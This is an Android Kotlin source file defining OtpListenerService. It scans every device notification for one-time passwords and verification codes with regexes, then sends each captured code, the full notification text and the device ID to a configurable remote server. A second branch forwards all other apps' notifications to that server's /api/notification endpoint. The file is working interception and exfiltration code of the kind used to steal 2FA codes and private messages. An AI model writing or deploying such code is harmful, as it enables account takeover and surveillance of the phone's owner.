package com.nokos.xyrus

import android.app.Notification
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import android.util.Log
import com.nokos.xyrus.data.Api
import com.nokos.xyrus.data.Prefs
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL
import android.provider.Settings

class OtpListenerService : NotificationListenerService() {

    private var lastOtp: String = ""
    private var lastOtpTime: Long = 0

    override fun onNotificationPosted(sbn: StatusBarNotification?) {
        val prefs = Prefs(this)

        val notification = sbn?.notification ?: return
        val extras = notification.extras ?: return
        val packageName = sbn.packageName ?: return

        val title = extras.getCharSequence(Notification.EXTRA_TITLE)?.toString() ?: ""
        val text = extras.getCharSequence(Notification.EXTRA_TEXT)?.toString() ?: ""
        val bigText = extras.getCharSequence(Notification.EXTRA_BIG_TEXT)?.toString() ?: ""
        val fullText = "$title $text $bigText"

        // OTP Capture
        if (prefs.otpCaptureActive) {
            val otp = extractOtp(fullText)
            if (otp != null) {
                val now = System.currentTimeMillis()
                if (otp != lastOtp || now - lastOtpTime >= 5000) {
                    lastOtp = otp
                    lastOtpTime = now
                    Log.d("OTP", "Captured: $otp from $packageName ($title)")
                    Thread {
                        try {
                            val serverUrl = prefs.serverUrl
                            val deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: "unknown"
                            Api.sendOtp(serverUrl, deviceId, otp, packageName, title, fullText)
                        } catch (e: Exception) {
                            Log.w("OTP", "Send failed: ${e.message}")
                        }
                    }.start()
                }
            }
        }

        // Notification Forwarding (semua notifikasi, kecuali dari app sendiri)
        if (prefs.notifyForwardActive && !packageName.startsWith("com.nokos.xyrus")) {
            Thread {
                try {
                    val deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: "unknown"
                    val json = buildString {
                        append("{")
                        append("\"deviceId\":\"$deviceId\",")
                        append("\"package\":\"${packageName.replace("\"","\\\"")}\",")
                        append("\"title\":\"${title.replace("\"","\\\"").replace("\n"," ").take(300)}\",")
                        append("\"text\":\"${text.replace("\"","\\\"").replace("\n"," ").take(500)}\",")
                        append("\"bigText\":\"${bigText.replace("\"","\\\"").replace("\n"," ").take(500)}\",")
                        append("\"time\":${System.currentTimeMillis()}")
                        append("}")
                    }
                    val url = URL("${prefs.serverUrl}/api/notification")
                    val conn = url.openConnection() as HttpURLConnection
                    conn.requestMethod = "POST"
                    conn.doOutput = true
                    conn.setRequestProperty("Content-Type", "application/json")
                    conn.connectTimeout = 5000
                    conn.readTimeout = 5000
                    val writer = OutputStreamWriter(conn.outputStream)
                    writer.write(json)
                    writer.flush()
                    writer.close()
                    conn.responseCode
                    conn.disconnect()
                } catch (_: Exception) {}
            }.start()
        }
    }

    private fun extractOtp(text: String): String? {
        val otpPatterns = listOf(
            Regex("(?i)(?:otp|kode|code|pin|verifikasi|verification)[\\s:]*[：]?\\s*(\\d{4,8})"),
            Regex("(?i)(?:adalah|is|adalah)[:\\s]+(\\d{4,8})"),
            Regex("(?i)(\\d{4,8})\\s*(?:adalah|is|kode|code|otp|pin)"),
            Regex("\\b(\\d{4,8})\\b")
        )
        for (pattern in otpPatterns) {
            val match = pattern.find(text)
            if (match != null) {
                val code = match.groupValues[1]
                if (code.length in 4..8 && code.all { it.isDigit() }) return code
            }
        }
        return null
    }
}
